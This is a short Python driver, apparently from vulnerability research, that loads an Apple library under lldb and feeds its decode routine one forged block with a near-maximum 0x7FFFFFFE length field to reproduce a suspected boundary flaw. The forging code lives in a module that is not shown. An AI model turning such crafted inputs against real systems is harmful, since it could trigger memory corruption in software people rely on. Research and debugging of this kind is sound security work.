"""lldb driver: load Apple lib, one forged MAX-1 decode. Own code."""
import os, sys
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from dlopen_harness import apple_decode, scratch_sizes, E05
from forge_v3 import run_block

if __name__ == "__main__":
    ds, es = scratch_sizes(E05)  # loads lib first (breakpoint resolves here)
    print(f"scratch {ds} {es}", flush=True)
    src = run_block(0x7FFFFFFE, first=True) + b"\xff"
    ret, out, _ = apple_decode(src, 1048576, E05)
    print(f"decode ret={ret} srclen={len(src)}", flush=True)
